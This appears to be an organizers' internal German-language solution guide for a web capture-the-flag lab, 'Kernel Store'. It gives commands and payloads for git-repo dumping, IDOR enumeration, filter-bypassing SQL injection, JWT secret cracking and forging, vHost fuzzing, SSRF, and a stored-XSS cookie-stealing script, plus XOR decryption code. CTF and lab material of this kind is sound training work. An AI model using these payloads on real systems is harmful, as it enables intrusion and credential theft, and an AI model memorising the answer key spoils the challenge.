# Kernel Store CTF — Musterlösung

Interne Lösungshinweise für die Organisatoren. **Nicht an Teilnehmer geben.**
Flag-Format: `KS{uuid4}`. Shop lokal unter `http://localhost:8080`, Admin-vHost
`admin.kernelstore.de` (per Host-Header oder `/etc/hosts`).

Automatischer Regressionstest aller Web-Challenges: `./solves/run_all.sh`.
c10 separat: `python3 solves/verify_c10_pcap.py`.

---

## Kapitel 1 — Recon

### c01 · Verstecktes Impressum (leicht)
1. `robots.txt` abrufen: `curl http://localhost:8080/robots.txt` → `Disallow: /backup/`.
2. `/backup/` öffnen — das Verzeichnis-Listing zeigt `impressum_2024_alt.html`.
3. Die Seite enthält im HTML-Kommentar die Flag und die Adresse `ops@kernelstore.de`.

```
curl -s http://localhost:8080/backup/impressum_2024_alt.html | grep KS
```

### c03 · Vergessene Versionsgeschichte (mittel)
1. `/.git/` ist erreichbar (ohne Listing, aber Einzeldateien laden): `curl http://localhost:8080/.git/HEAD`.
2. Repo dumpen: `git-dumper http://localhost:8080/.git/ dump` (oder GitTools).
3. `git log` zeigt vier Commits. Im Commit **„Admin-Panel Login + Config“** liegt in `config.py`:
   - `DEPLOY_TOKEN` = **Flag c03**
   - `ADMIN_USER` / `ADMIN_PASSWORD` (für c04 nötig)

```
git-dumper http://localhost:8080/.git/ dump && cd dump && git log -p | grep -E "KS\{|ADMIN_"
```

---

## Kapitel 2 — Initial Access

### c02 · Fremde Bestellungen (leicht, IDOR)
1. Kundenkonto anlegen, man sieht die eigene Bestellung unter `/order?id=<n>`.
2. Es wird nicht geprüft, wem die Bestellung gehört → IDs durchprobieren.
3. Bestellungen ab `1001`. Eine interne Betreiber-Bestellung (Notiz „Rückerstattungen NICHT auslösen“) enthält die Flag.

```
for i in (seq 1001 1080); curl -s --cookie-jar c --cookie c "http://localhost:8080/order?id=$i" | grep -q KS && echo $i; end
```

### c05 · Durchsuchbar (mittel, SQL-Injection)
1. Die Produktsuche ist SQL-injizierbar, blockt aber `union`/`select` in **Kleinschreibung**.
2. SQLite-Keywords sind case-insensitiv → `UnIoN SeLeCt` umgeht den Filter.
3. Versteckte Tabelle über `sqlite_master` finden: `ks_internal(note)`.
4. Spalten passend zu `products` (4 Stück), Flag in Spalte 2:

```
/search?q=zzz%' UnIoN SeLeCt 1, name, 1, 1 FROM sqlite_master WHERE type='table'-- -
/search?q=zzz%' UnIoN SeLeCt 1, note, 1, 1 FROM ks_internal-- -
```

### c06 · Wer darf hier rein? (mittel, JWT)
1. Als Kunde Token holen: `GET /api/token` → HS256-JWT mit `"role":"customer"`.
2. Secret per Wordlist knacken: `hashcat -m 16500 token.txt rockyou.txt` oder `jwt_tool`. Secret = **`letmein`**.
3. Token mit `"role":"staff"` neu signieren und abschicken:

```
GET /api/staff/summary   Header:  Authorization: Bearer <gefälschtes Token>
```
→ Flag in der JSON-Antwort. (`alg:none` funktioniert bewusst nicht.)

---

## Kapitel 3 — Admin-Bereich

### c04 · Die Hintertür (mittel, vHost + Credential-Reuse)
1. Admin-Panel läuft nicht unter `/admin`, sondern auf einem eigenen vHost.
2. vHost-Fuzzing: `ffuf -u http://localhost:8080/ -H "Host: FUZZ.kernelstore.de" -w subs.txt -fs <baseline>` → `admin.kernelstore.de`.
3. Login mit den Credentials aus **c03** (`ops` / Passwort aus dem Git-Commit) → Flag im Dashboard („Betreiber-Referenz“).

```
curl -s -H "Host: admin.kernelstore.de" --data "username=ops&password=<aus c03>" \
     --cookie-jar a http://localhost:8080/login
curl -s -H "Host: admin.kernelstore.de" --cookie a http://localhost:8080/ | grep KS
```

### c07 · Hereinspaziert (mittel–schwer, SSRF)
1. Im Admin-Dashboard gibt es „Produktbild per URL importieren“ und ein Widget **„Interne Dienste“** mit `abrechnung-intern:9000`.
2. Dieser Dienst ist vom Browser aus nicht erreichbar (eigenes internes Netz, kein Port). Nur der Shop kommt dran.
3. Über die Import-Funktion den internen Dienst abrufen (Loopback ist gesperrt, interne Hosts nicht):

```
POST /import   (Host: admin.kernelstore.de)   url=http://abrechnung-intern:9000/internal/payouts
```
→ Antwort enthält die Flag im Feld `audit_ref`.

### c08 · Der Admin liest mit (schwer, Stored XSS)
1. Auf `/reviews` (Kundenstimmen) werden Bewertungen ungefiltert gerendert → Stored XSS.
2. Ein Moderator-Bot besucht die Seite alle ~15 s mit einem Cookie `moderator_session` (= Flag, nicht HttpOnly).
3. Payload als Bewertung posten, der das Cookie an den Exfil-Eingang schickt:

```html
<script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>
```
4. Kurz warten, dann unter `/loot` die gestohlenen Cookies ablesen → Flag.

---

## Kapitel 4 — Beweise sichern

### c09 · Verschlüsselte Buchhaltung (mittel, Crypto)
1. Im Admin-Dashboard „Datenbank-Export“ laden (`/export`): Base64 → XOR mit wiederkehrendem Schlüssel.
2. Known-Plaintext: der Klartext ist JSON und beginnt mit `{"hinweis": "Interner Zahlungsexport"`.
3. Schlüsselstrom = `ciphertext XOR known`, kürzeste Periode = Schlüssel, damit alles entschlüsseln.
4. Flag im Feld `audit_ref`. (Alternativ klassische Repeating-Key-XOR-Analyse wie Cryptopals.)

```python
import base64
ct = base64.b64decode(open("zahlungen_export.b64","rb").read())
known = b'{"hinweis": "Interner Zahlungsexport"'
ks = bytes(c ^ p for c, p in zip(ct, known))
klen = next(k for k in range(1, len(ks)+1) if all(ks[i]==ks[i%k] for i in range(len(ks))))
key = ks[:klen]
print(bytes(ct[i]^key[i%klen] for i in range(len(ct))).decode())
```

### c10 · Follow the money (mittel, Forensik)
1. PCAP in Wireshark öffnen.
2. Die Streams zu `203.0.113.77:8080` (Cash-out-Server) sind interessant — Rechtsklick → **Follow → HTTP Stream**.
3. Die POST-Anfrage `/api/v2/transfer` zeigt im Body die Ziel-IBAN des Geldwäsche-Kontos und im Header `X-Audit-Token` einen Base64-Wert.
4. `X-Audit-Token` base64-dekodieren → Flag.

```
echo 'S1N7...==' | base64 -d
```

---

## Abhängigkeiten (Verkettung)

- **c03 → c04 → c07 / c09**: Der Git-Fund liefert die Admin-Credentials, der Admin-Bereich schaltet SSRF (c07), den Export (c09) und ist Voraussetzung dafür.
- **c01** nennt `ops@kernelstore.de` — derselbe Autor taucht später im Git-Verlauf (c03) auf.
- **c06** ist ein unabhängiger zweiter Weg zu erhöhten Rechten (Staff) neben dem Admin-Login.

## Empfohlene Reihenfolge / Punkte
c01 (100) · c02 (150) · c03 (200) · c04 (250) · c05 (250) · c06 (300) · c07 (350) · c08 (400) · c09 (300) · c10 (300)
